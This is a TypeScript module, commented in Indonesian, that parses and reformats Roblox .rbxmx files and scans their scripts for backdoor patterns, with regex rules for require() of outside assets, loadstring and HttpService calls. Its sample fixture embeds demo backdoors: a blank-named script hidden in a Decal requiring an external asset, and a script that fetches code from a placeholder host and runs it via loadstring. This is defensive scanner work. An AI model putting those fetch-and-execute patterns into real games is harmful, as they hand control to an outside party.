// Mesin RBXMX CrestTools: parser + inspector + backdoor scanner + formatter.
//
// File .rbxmx adalah XML. Parser di sini ditulis sendiri (subset XML yang
// dipakai Roblox: elemen, atribut, teks, CDATA, komentar, processing
// instruction, entity) supaya:
//   1. Bisa diuji di Node tanpa DOMParser (browser-only).
//   2. Isi teks/CDATA — terutama Source script — dipertahankan persis
//      byte-per-byte saat di-format ulang. Yang dirapikan hanya indentasi
//      antar elemen; isi teks tidak pernah disentuh.
//   3. Jadi fondasi export GUI Editor nanti (bangun XmlNode -> serialize).
//
// Keamanan: source script dari file user TIDAK pernah dieksekusi di sini.
// Scanner hanya mencocokkan pola teks. UI wajib merender semua isi file
// sebagai teks biasa.

export type XmlNodeKind = "element" | "text" | "cdata" | "comment" | "pi" | "doctype";

export interface XmlAttribute {
  name: string;
  /** Nilai ter-decode (entity sudah dibuka). */
  value: string;
}

export interface XmlNode {
  kind: XmlNodeKind;
  /** Nama tag untuk kind "element". */
  tag: string;
  attributes: XmlAttribute[];
  children: XmlNode[];
  /**
   * Untuk text: isi mentah persis seperti di file (entity belum dibuka),
   * supaya serialize ulang tidak mengubah byte. Untuk cdata: isi CDATA
   * persis. Untuk comment/pi/doctype: isi mentah di antara penandanya.
   */
  raw: string;
  /** ID internal instance (hanya untuk node Item hasil parse). Tidak diserialisasi. */
  instanceId: number | null;
}

export interface RbxmxProperty {
  name: string;
  /** Tag XML property, mis. "string", "ProtectedString", "UDim2", "Ref". */
  type: string;
  /** Nilai terbaca: teks ter-decode, atau ringkasan anak untuk tipe terstruktur. */
  value: string;
}

export interface RbxmxInstance {
  /** ID unik internal dalam satu dokumen (urutan parse). */
  id: number;
  className: string;
  /** Property Name; string kosong kalau tidak ada. */
  name: string;
  referent: string | null;
  properties: RbxmxProperty[];
  children: RbxmxInstance[];
  /** Jalur nama dari root, mis. "Model Gratis > Part > Script". */
  path: string;
  /** Isi property Source untuk Script/LocalScript/ModuleScript, kalau ada. */
  scriptSource: string | null;
  node: XmlNode;
}

export interface RbxmxDocument {
  /** Node level atas dokumen (deklarasi XML, komentar, elemen <roblox>). */
  topLevel: XmlNode[];
  root: XmlNode;
  instances: RbxmxInstance[];
  /** Semua instance rata, urutan parse. */
  allInstances: RbxmxInstance[];
  classCounts: { className: string; count: number }[];
  scriptCount: number;
}

export class RbxmxParseError extends Error {
  constructor(message: string) {
    super(message);
    this.name = "RbxmxParseError";
  }
}

export const SCRIPT_CLASSES = new Set(["Script", "LocalScript", "ModuleScript"]);

/** Signature file .rbxm biner: "<roblox!" diikuti byte biner. */
export function looksLikeBinaryRbxm(head: string): boolean {
  return head.startsWith("<roblox!");
}

const MAX_NODES = 600_000;
const MAX_DEPTH = 256;

// ---------------------------------------------------------------------------
// Entity
// ---------------------------------------------------------------------------

const NAMED_ENTITIES: Record<string, string> = {
  amp: "&",
  lt: "<",
  gt: ">",
  quot: '"',
  apos: "'",
};

export function decodeEntities(raw: string): string {
  if (!raw.includes("&")) return raw;
  return raw.replace(/&(#x[0-9a-fA-F]+|#\d+|[a-zA-Z]+);/g, (whole, body: string) => {
    if (body.startsWith("#x") || body.startsWith("#X")) {
      const code = parseInt(body.slice(2), 16);
      return Number.isFinite(code) ? safeFromCodePoint(code, whole) : whole;
    }
    if (body.startsWith("#")) {
      const code = parseInt(body.slice(1), 10);
      return Number.isFinite(code) ? safeFromCodePoint(code, whole) : whole;
    }
    return NAMED_ENTITIES[body] ?? whole;
  });
}

function safeFromCodePoint(code: number, fallback: string): string {
  try {
    return String.fromCodePoint(code);
  } catch {
    return fallback;
  }
}

function escapeAttribute(value: string): string {
  return value
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

// ---------------------------------------------------------------------------
// Parser XML subset
// ---------------------------------------------------------------------------

function makeNode(kind: XmlNodeKind, tag = "", raw = ""): XmlNode {
  return { kind, tag, attributes: [], children: [], raw, instanceId: null };
}

export function parseXml(xml: string): XmlNode[] {
  const topLevel: XmlNode[] = [];
  const stack: XmlNode[] = [];
  let nodeCount = 0;
  let i = 0;
  const len = xml.length;

  const fail = (message: string, at: number): never => {
    const before = xml.slice(0, at);
    const line = before.split("\n").length;
    const col = at - before.lastIndexOf("\n");
    throw new RbxmxParseError(`${message} (baris ${line}, kolom ${col})`);
  };

  const pushNode = (node: XmlNode) => {
    nodeCount += 1;
    if (nodeCount > MAX_NODES) {
      fail("File terlalu kompleks (node XML kebanyakan).", i);
    }
    const parent = stack[stack.length - 1];
    if (parent) parent.children.push(node);
    else topLevel.push(node);
  };

  while (i < len) {
    const lt = xml.indexOf("<", i);
    if (lt === -1) {
      const text = xml.slice(i);
      if (text.length > 0) pushNode(makeNode("text", "", text));
      break;
    }
    if (lt > i) {
      pushNode(makeNode("text", "", xml.slice(i, lt)));
      i = lt;
    }

    if (xml.startsWith("<!--", i)) {
      const end = xml.indexOf("-->", i + 4);
      if (end === -1) fail("Komentar XML tidak ditutup.", i);
      pushNode(makeNode("comment", "", xml.slice(i + 4, end)));
      i = end + 3;
      continue;
    }

    if (xml.startsWith("<![CDATA[", i)) {
      const end = xml.indexOf("]]>", i + 9);
      if (end === -1) fail("CDATA tidak ditutup.", i);
      pushNode(makeNode("cdata", "", xml.slice(i + 9, end)));
      i = end + 3;
      continue;
    }

    if (xml.startsWith("<?", i)) {
      const end = xml.indexOf("?>", i + 2);
      if (end === -1) fail("Processing instruction tidak ditutup.", i);
      pushNode(makeNode("pi", "", xml.slice(i + 2, end)));
      i = end + 2;
      continue;
    }

    if (xml.startsWith("<!", i)) {
      // DOCTYPE / deklarasi lain. Hormati kurung siku internal subset.
      let j = i + 2;
      let bracketDepth = 0;
      while (j < len) {
        const ch = xml[j];
        if (ch === "[") bracketDepth += 1;
        else if (ch === "]") bracketDepth -= 1;
        else if (ch === ">" && bracketDepth <= 0) break;
        j += 1;
      }
      if (j >= len) fail("Deklarasi <!...> tidak ditutup.", i);
      pushNode(makeNode("doctype", "", xml.slice(i + 2, j)));
      i = j + 1;
      continue;
    }

    if (xml.startsWith("</", i)) {
      const end = xml.indexOf(">", i + 2);
      if (end === -1) fail("Tag penutup tidak lengkap.", i);
      const tag = xml.slice(i + 2, end).trim();
      const open = stack.pop();
      if (!open) {
        fail(`Tag penutup </${tag}> tanpa tag pembuka.`, i);
      } else if (open.tag !== tag) {
        fail(`Tag tidak cocok: <${open.tag}> ditutup </${tag}>.`, i);
      }
      i = end + 1;
      continue;
    }

    // Tag pembuka / self-closing.
    let j = i + 1;
    while (j < len && !/[\s/>]/.test(xml[j])) j += 1;
    const tag = xml.slice(i + 1, j);
    if (!tag) fail("Tag kosong tidak valid.", i);
    const node = makeNode("element", tag);
    let selfClosing = false;

    for (;;) {
      while (j < len && /\s/.test(xml[j])) j += 1;
      if (j >= len) fail(`Tag <${tag}> tidak ditutup.`, i);
      if (xml.startsWith("/>", j)) {
        selfClosing = true;
        j += 2;
        break;
      }
      if (xml[j] === ">") {
        j += 1;
        break;
      }
      // Atribut: nama="nilai" atau nama='nilai'
      const nameStart = j;
      while (j < len && !/[\s=/>]/.test(xml[j])) j += 1;
      const attrName = xml.slice(nameStart, j);
      if (!attrName) fail(`Atribut tidak valid di <${tag}>.`, j);
      while (j < len && /\s/.test(xml[j])) j += 1;
      let attrValue = "";
      if (xml[j] === "=") {
        j += 1;
        while (j < len && /\s/.test(xml[j])) j += 1;
        const quote = xml[j];
        if (quote !== '"' && quote !== "'") {
          fail(`Nilai atribut ${attrName} harus pakai tanda kutip.`, j);
        }
        const valueEnd = xml.indexOf(quote, j + 1);
        if (valueEnd === -1) fail(`Nilai atribut ${attrName} tidak ditutup.`, j);
        attrValue = decodeEntities(xml.slice(j + 1, valueEnd));
        j = valueEnd + 1;
      }
      node.attributes.push({ name: attrName, value: attrValue });
    }

    pushNode(node);
    if (!selfClosing) {
      if (stack.length >= MAX_DEPTH) {
        fail("Struktur XML terlalu dalam (kemungkinan file rusak).", i);
      }
      stack.push(node);
    }
    i = j;
  }

  if (stack.length > 0) {
    fail(`Tag <${stack[stack.length - 1].tag}> tidak pernah ditutup.`, len);
  }
  return topLevel;
}

// ---------------------------------------------------------------------------
// Serializer / formatter
// ---------------------------------------------------------------------------

function serializeAttributes(node: XmlNode): string {
  if (node.attributes.length === 0) return "";
  return node.attributes
    .map((attr) => ` ${attr.name}="${escapeAttribute(attr.value)}"`)
    .join("");
}

/**
 * Serialize satu node dengan indentasi rapi.
 * Aturan emas: kalau elemen punya anak teks non-whitespace atau CDATA,
 * isinya ditulis inline persis seperti aslinya (raw) — Source script dan
 * nilai property tidak berubah satu byte pun. Indentasi hanya ditambah
 * di antara elemen anak.
 */
export function serializeXmlNode(node: XmlNode, depth: number): string {
  const indent = "  ".repeat(depth);
  switch (node.kind) {
    case "text":
      return node.raw;
    case "cdata":
      return `<![CDATA[${node.raw}]]>`;
    case "comment":
      return `${indent}<!--${node.raw}-->`;
    case "pi":
      return `${indent}<?${node.raw}?>`;
    case "doctype":
      return `${indent}<!${node.raw}>`;
    case "element": {
      const attrs = serializeAttributes(node);
      if (node.children.length === 0) {
        return `${indent}<${node.tag}${attrs}/>`;
      }
      const hasMeaningfulText = node.children.some(
        (child) =>
          child.kind === "cdata" ||
          (child.kind === "text" && child.raw.trim().length > 0),
      );
      const hasElementChild = node.children.some((c) => c.kind === "element");
      if (hasMeaningfulText || !hasElementChild) {
        const inner = node.children
          .map((child) =>
            child.kind === "element"
              ? serializeXmlNode(child, 0).trimStart()
              : serializeXmlNode(child, 0),
          )
          .join("");
        return `${indent}<${node.tag}${attrs}>${inner}</${node.tag}>`;
      }
      const inner = node.children
        .filter((child) => !(child.kind === "text" && child.raw.trim() === ""))
        .map((child) => serializeXmlNode(child, depth + 1))
        .join("\n");
      return `${indent}<${node.tag}${attrs}>\n${inner}\n${indent}</${node.tag}>`;
    }
  }
}

export function serializeDocument(topLevel: XmlNode[]): string {
  return (
    topLevel
      .filter((node) => !(node.kind === "text" && node.raw.trim() === ""))
      .map((node) => serializeXmlNode(node, 0))
      .join("\n") + "\n"
  );
}

export function cloneXmlNode(node: XmlNode): XmlNode {
  return {
    kind: node.kind,
    tag: node.tag,
    attributes: node.attributes.map((a) => ({ ...a })),
    children: node.children.map(cloneXmlNode),
    raw: node.raw,
    instanceId: node.instanceId,
  };
}

// ---------------------------------------------------------------------------
// Parse RBXMX jadi instance tree
// ---------------------------------------------------------------------------

function attrValue(node: XmlNode, name: string): string | null {
  return node.attributes.find((a) => a.name === name)?.value ?? null;
}

/** Teks terbaca dari node: gabungan text (ter-decode) + CDATA. */
function textContent(node: XmlNode): string {
  let out = "";
  for (const child of node.children) {
    if (child.kind === "text") out += decodeEntities(child.raw);
    else if (child.kind === "cdata") out += child.raw;
  }
  return out;
}

function propertyValue(node: XmlNode): string {
  const elementChildren = node.children.filter((c) => c.kind === "element");
  if (elementChildren.length === 0) return textContent(node);
  // Tipe terstruktur (UDim2, Vector3, CFrame, Color3, ...):
  // ringkas daun-daunnya jadi "X=0.5, Y=0" biar terbaca di panel detail.
  const parts: string[] = [];
  const walk = (n: XmlNode, prefix: string) => {
    const kids = n.children.filter((c) => c.kind === "element");
    if (kids.length === 0) {
      parts.push(`${prefix}${n.tag}=${textContent(n).trim()}`);
      return;
    }
    for (const kid of kids) walk(kid, prefix);
  };
  for (const child of elementChildren) walk(child, "");
  return parts.join(", ");
}

export function parseRbxmx(xml: string): RbxmxDocument {
  if (looksLikeBinaryRbxm(xml.slice(0, 16))) {
    throw new RbxmxParseError(
      "Ini file .rbxm biner, belum didukung. Export ulang dari Studio sebagai .rbxmx ya.",
    );
  }
  const topLevel = parseXml(xml);
  const root = topLevel.find((n) => n.kind === "element");
  if (!root || root.tag !== "roblox") {
    throw new RbxmxParseError(
      "Isi file bukan RBXMX: elemen akar <roblox> tidak ditemukan. Pastikan file hasil Save to File dari Roblox Studio.",
    );
  }

  const allInstances: RbxmxInstance[] = [];
  let nextId = 1;

  const buildInstance = (node: XmlNode, parentPath: string): RbxmxInstance => {
    const className = attrValue(node, "class") ?? "Unknown";
    const referent = attrValue(node, "referent");
    const properties: RbxmxProperty[] = [];
    const propsNode = node.children.find(
      (c) => c.kind === "element" && c.tag === "Properties",
    );
    if (propsNode) {
      for (const propNode of propsNode.children) {
        if (propNode.kind !== "element") continue;
        properties.push({
          name: attrValue(propNode, "name") ?? propNode.tag,
          type: propNode.tag,
          value: propertyValue(propNode),
        });
      }
    }
    const name = properties.find((p) => p.name === "Name")?.value ?? "";
    const display = name.trim() ? name : className;
    const path = parentPath ? `${parentPath} > ${display}` : display;
    const sourceProp = properties.find((p) => p.name === "Source");
    const instance: RbxmxInstance = {
      id: nextId,
      className,
      name,
      referent,
      properties,
      children: [],
      path,
      scriptSource:
        SCRIPT_CLASSES.has(className) && sourceProp ? sourceProp.value : null,
      node,
    };
    nextId += 1;
    node.instanceId = instance.id;
    allInstances.push(instance);
    for (const child of node.children) {
      if (child.kind === "element" && child.tag === "Item") {
        instance.children.push(buildInstance(child, path));
      }
    }
    return instance;
  };

  const instances: RbxmxInstance[] = [];
  for (const child of root.children) {
    if (child.kind === "element" && child.tag === "Item") {
      instances.push(buildInstance(child, ""));
    }
  }
  if (instances.length === 0) {
    throw new RbxmxParseError(
      "Tidak ada instance (<Item>) di dalam file ini. Mungkin file kosong atau bukan model.",
    );
  }

  const counts = new Map<string, number>();
  let scriptCount = 0;
  for (const inst of allInstances) {
    counts.set(inst.className, (counts.get(inst.className) ?? 0) + 1);
    if (SCRIPT_CLASSES.has(inst.className)) scriptCount += 1;
  }
  const classCounts = [...counts.entries()]
    .map(([className, count]) => ({ className, count }))
    .sort((a, b) => b.count - a.count || a.className.localeCompare(b.className));

  return { topLevel, root, instances, allInstances, classCounts, scriptCount };
}

/** Download .rbxmx terformat rapi. Isi teks/CDATA tidak berubah. */
export function formatRbxmx(doc: RbxmxDocument): string {
  return serializeDocument(doc.topLevel);
}

// ---------------------------------------------------------------------------
// Backdoor scanner
// ---------------------------------------------------------------------------

export type Severity = "bahaya" | "hati-hati" | "info";
export type Verdict = "aman" | "hati-hati" | "bahaya";

export interface ScanFinding {
  patternId: string;
  severity: Severity;
  title: string;
  explanation: string;
  instanceId: number;
  className: string;
  name: string;
  path: string;
  /** Baris di dalam Source (1-based), null kalau temuan bukan dari source. */
  line: number | null;
  excerpt: string | null;
}

export interface ScriptInfo {
  instanceId: number;
  className: string;
  name: string;
  path: string;
  sourceLines: number;
  findingCount: number;
  worstSeverity: Severity | null;
}

export interface ScanReport {
  scripts: ScriptInfo[];
  findings: ScanFinding[];
  verdict: Verdict;
  counts: Record<Severity, number>;
  /** ID instance script yang punya temuan bahaya/hati-hati. */
  flaggedInstanceIds: number[];
}

const SEVERITY_RANK: Record<Severity, number> = {
  info: 0,
  "hati-hati": 1,
  bahaya: 2,
};

interface PatternRule {
  id: string;
  severity: Severity;
  title: string;
  explanation: string;
  regex: RegExp;
}

const SOURCE_RULES: PatternRule[] = [
  {
    id: "require-asset-id",
    severity: "bahaya",
    title: "require() ke asset ID luar",
    explanation:
      "Script memuat ModuleScript dari asset ID di luar model ini. Isinya tidak ikut ter-scan dan bisa diganti pemiliknya kapan saja — pola backdoor paling klasik di model gratisan.",
    regex: /\brequire\s*\(\s*(\d{3,})\s*\)/,
  },
  {
    id: "require-rbxassetid",
    severity: "bahaya",
    title: "require() ke rbxassetid luar",
    explanation:
      "Sama seperti require(asset ID): kode yang dijalankan berasal dari luar model dan tidak bisa diperiksa dari file ini.",
    regex: /\brequire\s*\(\s*["']rbxassetid:\/\/(\d+)/,
  },
  {
    id: "loadstring",
    severity: "bahaya",
    title: "loadstring()",
    explanation:
      "Menjalankan kode dari string saat runtime. Backdoor sering memakai ini buat menjalankan payload yang disembunyikan/diunduh, jadi isinya tidak kelihatan saat dibaca.",
    regex: /\bloadstring\s*\(/,
  },
  {
    id: "insert-loadasset",
    severity: "bahaya",
    title: "InsertService:LoadAsset()",
    explanation:
      "Memasukkan asset dari luar ke game saat runtime. Asset sisipan itu bisa berisi script apa pun dan tidak ikut ter-scan di sini.",
    regex: /\bLoadAsset\s*\(/,
  },
  {
    id: "http-service",
    severity: "hati-hati",
    title: "HttpService",
    explanation:
      "Script mengakses layanan HTTP. Bisa sah (webhook, API), tapi juga jalur umum backdoor buat mengambil payload atau mengirim data keluar. Cek URL tujuannya.",
    regex: /\bHttpService\b/,
  },
  {
    id: "http-request",
    severity: "hati-hati",
    title: "Request HTTP (GetAsync/PostAsync/RequestAsync)",
    explanation:
      "Script benar-benar melakukan request keluar. Pastikan URL-nya kamu kenal dan datanya bukan data pemain yang dikirim diam-diam.",
    regex: /\b(?:GetAsync|PostAsync|RequestAsync)\s*\(/,
  },
  {
    id: "getfenv-setfenv",
    severity: "hati-hati",
    title: "getfenv/setfenv",
    explanation:
      "Mengutak-atik environment fungsi. Jarang dibutuhkan script normal; sering muncul di kode ter-obfuscate atau yang menyembunyikan perilaku aslinya.",
    regex: /\b(?:getfenv|setfenv)\s*\(/,
  },
  {
    id: "teleport-service",
    severity: "hati-hati",
    title: "TeleportService",
    explanation:
      "Script bisa memindahkan pemain ke place lain. Sah untuk portal antar-game, mencurigakan kalau muncul di model yang tidak berhubungan dengan teleport.",
    regex: /\bTeleportService\b/,
  },
  {
    id: "marketplace-prompt",
    severity: "hati-hati",
    title: "Prompt pembelian MarketplaceService",
    explanation:
      "Script memunculkan prompt beli GamePass/DevProduct. Waspada kalau ID produknya bukan punyamu — pemain bisa diarahkan membeli produk orang lain.",
    regex:
      /\bPrompt(?:ProductPurchase|GamePassPurchase|Purchase|BundlePurchase|RobloxPurchase|PremiumPurchase)\s*\(/,
  },
];

/** Class induk yang tidak wajar menampung script (indikasi disembunyikan). */
const SUSPICIOUS_PARENTS = new Set([
  "Decal",
  "Texture",
  "ImageLabel",
  "ImageButton",
  "Sound",
  "Sky",
  "Shirt",
  "Pants",
  "ShirtGraphic",
  "CharacterMesh",
  "SpecialMesh",
  "BlockMesh",
  "CylinderMesh",
  "FileMesh",
]);

function lineOf(source: string, index: number): { line: number; excerpt: string } {
  const before = source.slice(0, index);
  const line = before.split("\n").length;
  const lineStart = before.lastIndexOf("\n") + 1;
  let lineEnd = source.indexOf("\n", index);
  if (lineEnd === -1) lineEnd = source.length;
  const rawLine = source.slice(lineStart, lineEnd).trim();
  const excerpt = rawLine.length > 140 ? `${rawLine.slice(0, 140)}…` : rawLine;
  return { line, excerpt };
}

function obfuscationFindings(
  source: string,
  base: Omit<ScanFinding, "patternId" | "severity" | "title" | "explanation" | "line" | "excerpt">,
): ScanFinding[] {
  const findings: ScanFinding[] = [];

  const escapes = source.match(/\\(?:\d{1,3})/g) ?? [];
  if (escapes.length >= 20) {
    findings.push({
      ...base,
      patternId: "obfuscation-escapes",
      severity: "hati-hati",
      title: `String escape \\ddd padat (${escapes.length}×)`,
      explanation:
        "Banyak karakter ditulis sebagai kode angka (mis. \\104\\101). Teknik umum menyembunyikan teks/URL dari pembacaan manusia dan scanner sederhana.",
      line: null,
      excerpt: null,
    });
  }

  const stringChars = source.match(/\bstring\.char\s*\(/g) ?? [];
  if (stringChars.length >= 10) {
    findings.push({
      ...base,
      patternId: "obfuscation-string-char",
      severity: "hati-hati",
      title: `Rantai string.char panjang (${stringChars.length}×)`,
      explanation:
        "Teks dirakit dari kode karakter satu-satu. Biasanya dipakai menyembunyikan nama service, URL, atau potongan kode dari mata manusia.",
      line: null,
      excerpt: null,
    });
  }

  const lines = source.split("\n");
  for (let idx = 0; idx < lines.length; idx += 1) {
    const line = lines[idx];
    if (line.length >= 400) {
      const spaces = (line.match(/ /g) ?? []).length;
      if (spaces / line.length < 0.02) {
        findings.push({
          ...base,
          patternId: "obfuscation-long-line",
          severity: "hati-hati",
          title: `Baris super panjang tanpa spasi (${line.length} karakter)`,
          explanation:
            "Satu baris raksasa hampir tanpa spasi adalah ciri khas kode hasil obfuscator/minifier. Isinya sengaja dibuat tidak terbaca.",
          line: idx + 1,
          excerpt: `${line.trim().slice(0, 140)}…`,
        });
        break;
      }
    }
  }

  return findings;
}

/**
 * Scan satu Source script dengan aturan yang sama persis untuk mode file
 * (.rbxmx) dan mode tempel script. Temuan kontekstual file (script
 * tersembunyi, nama kosong, LinkedSource) ditangani pemanggil, bukan di sini.
 */
export function scanScriptSource(
  source: string,
  base: Omit<
    ScanFinding,
    "patternId" | "severity" | "title" | "explanation" | "line" | "excerpt"
  >,
): ScanFinding[] {
  if (source.trim().length === 0) return [];
  const findings: ScanFinding[] = [];
  for (const rule of SOURCE_RULES) {
    const match = rule.regex.exec(source);
    if (!match) continue;
    const { line, excerpt } = lineOf(source, match.index);
    findings.push({
      ...base,
      patternId: rule.id,
      severity: rule.severity,
      title: rule.title,
      explanation: rule.explanation,
      line,
      excerpt,
    });
  }
  findings.push(...obfuscationFindings(source, base));
  findings.sort(
    (a, b) =>
      SEVERITY_RANK[b.severity] - SEVERITY_RANK[a.severity] ||
      (a.line ?? Number.MAX_SAFE_INTEGER) - (b.line ?? Number.MAX_SAFE_INTEGER),
  );
  return findings;
}

export interface PastedScriptReport {
  findings: ScanFinding[];
  verdict: Verdict;
  counts: Record<Severity, number>;
  className: string;
  name: string;
  sourceLines: number;
}

/**
 * Scan script hasil tempelan user (mode "Tempel Script").
 * Nama kosong diganti nama netral dan tidak menghasilkan temuan info
 * "nama kosong" — di mode ini nama memang opsional.
 */
export function scanPastedScript(
  source: string,
  className: string,
  name?: string,
): PastedScriptReport {
  const displayName = name?.trim() ? name.trim() : "Script tempelan";
  const findings = scanScriptSource(source, {
    instanceId: 0,
    className,
    name: displayName,
    path: displayName,
  });
  const counts: Record<Severity, number> = { bahaya: 0, "hati-hati": 0, info: 0 };
  for (const finding of findings) counts[finding.severity] += 1;
  const verdict: Verdict =
    counts.bahaya > 0 ? "bahaya" : counts["hati-hati"] > 0 ? "hati-hati" : "aman";
  return {
    findings,
    verdict,
    counts,
    className,
    name: displayName,
    sourceLines: source.length === 0 ? 0 : source.split("\n").length,
  };
}

export function scanRbxmx(doc: RbxmxDocument): ScanReport {
  const findings: ScanFinding[] = [];
  const parentClassOf = new Map<number, string>();
  const walkParents = (instances: RbxmxInstance[], parentClass: string | null) => {
    for (const inst of instances) {
      if (parentClass) parentClassOf.set(inst.id, parentClass);
      walkParents(inst.children, inst.className);
    }
  };
  walkParents(doc.instances, null);

  for (const inst of doc.allInstances) {
    if (!SCRIPT_CLASSES.has(inst.className)) continue;
    const base = {
      instanceId: inst.id,
      className: inst.className,
      name: inst.name,
      path: inst.path,
    };

    const parentClass = parentClassOf.get(inst.id);
    if (parentClass && SUSPICIOUS_PARENTS.has(parentClass)) {
      findings.push({
        ...base,
        patternId: "hidden-script-parent",
        severity: "hati-hati",
        title: `Script bersembunyi di dalam ${parentClass}`,
        explanation: `${inst.className} normalnya tidak ditaruh di dalam ${parentClass}. Penempatan seperti ini sering dipakai menyembunyikan script dari pemeriksaan sekilas di Explorer.`,
        line: null,
        excerpt: null,
      });
    }

    if (inst.name.trim() === "") {
      findings.push({
        ...base,
        patternId: "blank-script-name",
        severity: "info",
        title: "Nama script kosong/spasi",
        explanation:
          "Script tanpa nama yang jelas lebih gampang terlewat saat memeriksa model di Explorer. Belum tentu jahat, tapi layak dilihat isinya.",
        line: null,
        excerpt: null,
      });
    }

    const linkedSource = inst.properties.find((p) => p.name === "LinkedSource");
    if (linkedSource && /rbxassetid:\/\/\d+/.test(linkedSource.value)) {
      findings.push({
        ...base,
        patternId: "linked-source",
        severity: "bahaya",
        title: "LinkedSource ke asset luar",
        explanation:
          "Source script ini ditautkan ke asset di luar model, jadi kode yang sebenarnya jalan tidak ada di file ini dan bisa berubah tanpa kamu tahu.",
        line: null,
        excerpt: linkedSource.value.trim().slice(0, 140),
      });
    }

    const source = inst.scriptSource ?? "";
    findings.push(...scanScriptSource(source, base));
  }

  findings.sort(
    (a, b) =>
      SEVERITY_RANK[b.severity] - SEVERITY_RANK[a.severity] ||
      a.path.localeCompare(b.path),
  );

  const counts: Record<Severity, number> = { bahaya: 0, "hati-hati": 0, info: 0 };
  for (const finding of findings) counts[finding.severity] += 1;

  const verdict: Verdict =
    counts.bahaya > 0 ? "bahaya" : counts["hati-hati"] > 0 ? "hati-hati" : "aman";

  const flagged = new Set<number>();
  for (const finding of findings) {
    if (finding.severity !== "info") flagged.add(finding.instanceId);
  }

  const scripts: ScriptInfo[] = doc.allInstances
    .filter((inst) => SCRIPT_CLASSES.has(inst.className))
    .map((inst) => {
      const own = findings.filter((f) => f.instanceId === inst.id);
      const worst = own.reduce<Severity | null>(
        (acc, f) =>
          acc === null || SEVERITY_RANK[f.severity] > SEVERITY_RANK[acc]
            ? f.severity
            : acc,
        null,
      );
      return {
        instanceId: inst.id,
        className: inst.className,
        name: inst.name,
        path: inst.path,
        sourceLines: inst.scriptSource ? inst.scriptSource.split("\n").length : 0,
        findingCount: own.length,
        worstSeverity: worst,
      };
    });

  return {
    scripts,
    findings,
    verdict,
    counts,
    flaggedInstanceIds: [...flagged],
  };
}

/**
 * Salinan dokumen tanpa instance script yang ter-flag (bahaya/hati-hati).
 * Property Ref yang menunjuk referent script terbuang dibiarkan apa adanya
 * (menggantung) — pemanggil wajib memperingatkan user untuk uji di Studio.
 */
export function removeFlaggedScripts(
  doc: RbxmxDocument,
  flaggedInstanceIds: number[],
): { xml: string; removedPaths: string[] } {
  const flagged = new Set(flaggedInstanceIds);
  const removedPaths: string[] = [];
  const pathById = new Map(doc.allInstances.map((i) => [i.id, i.path]));

  const prune = (node: XmlNode): XmlNode | null => {
    if (
      node.kind === "element" &&
      node.tag === "Item" &&
      node.instanceId !== null &&
      flagged.has(node.instanceId)
    ) {
      removedPaths.push(pathById.get(node.instanceId) ?? `instance #${node.instanceId}`);
      return null;
    }
    const copy = cloneXmlNode({ ...node, children: [] });
    for (const child of node.children) {
      const kept = prune(child);
      if (kept) copy.children.push(kept);
    }
    return copy;
  };

  const topLevel: XmlNode[] = [];
  for (const node of doc.topLevel) {
    const kept = prune(node);
    if (kept) topLevel.push(kept);
  }
  return { xml: serializeDocument(topLevel), removedPaths };
}

// ---------------------------------------------------------------------------
// Contoh model bawaan (buat tombol "Coba contoh" + fixture uji)
// ---------------------------------------------------------------------------

const OBFUSCATED_SAMPLE = Array.from({ length: 24 }, (_, i) => `\\${104 + (i % 20)}`).join("");

export const SAMPLE_RBXMX_NAME = "contoh-model-gratisan.rbxmx";

export const SAMPLE_RBXMX_XML = `<?xml version="1.0" encoding="utf-8"?>
<roblox xmlns:xmime="http://www.w3.org/2005/05/xmlmime" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xsi:noNamespaceSchemaLocation="http://www.roblox.com/roblox.xsd" version="4">
  <External>null</External>
  <External>nil</External>
  <Item class="Model" referent="RBX0">
    <Properties>
      <string name="Name">Toko &amp; Kafe &lt;Promo&gt;</string>
    </Properties>
    <Item class="Part" referent="RBX1">
      <Properties>
        <string name="Name">Meja</string>
        <Vector3 name="size"><X>4</X><Y>1</Y><Z>2</Z></Vector3>
        <bool name="Anchored">true</bool>
      </Properties>
      <Item class="Decal" referent="RBX2">
        <Properties>
          <string name="Name">Logo</string>
          <Content name="Texture"><url>rbxassetid://120352828007436</url></Content>
        </Properties>
        <Item class="Script" referent="RBX3">
          <Properties>
            <string name="Name"> </string>
            <ProtectedString name="Source"><![CDATA[local m = require(123456789)
m.init()]]></ProtectedString>
          </Properties>
        </Item>
      </Item>
    </Item>
    <Item class="Script" referent="RBX4">
      <Properties>
        <string name="Name">LampuOtomatis</string>
        <ProtectedString name="Source"><![CDATA[-- Script bersih contoh
local lampu = script.Parent
if lampu.Brightness < 2 and lampu.Enabled then
	print("nyala & terang > gelap")
end]]></ProtectedString>
      </Properties>
    </Item>
    <Item class="ModuleScript" referent="RBX5">
      <Properties>
        <string name="Name">Helper</string>
        <ProtectedString name="Source">local data = require("rbxassetid://987654321")
return data</ProtectedString>
      </Properties>
    </Item>
    <Item class="LocalScript" referent="RBX6">
      <Properties>
        <string name="Name">ClientHandler</string>
        <ProtectedString name="Source"><![CDATA[local HttpService = game:GetService("HttpService")
local payload = HttpService:GetAsync("https://contoh.invalid/x")
loadstring(payload)()
local s = "${OBFUSCATED_SAMPLE}"]]></ProtectedString>
      </Properties>
    </Item>
    <Item class="ImageLabel" referent="RBX7">
      <Properties>
        <string name="Name">Banner</string>
        <Content name="Image"><url>rbxassetid://120352828007436</url></Content>
        <UDim2 name="Size"><XS>0.5</XS><XO>0</XO><YS>0</YS><YO>120</YO></UDim2>
      </Properties>
    </Item>
  </Item>
</roblox>
`;
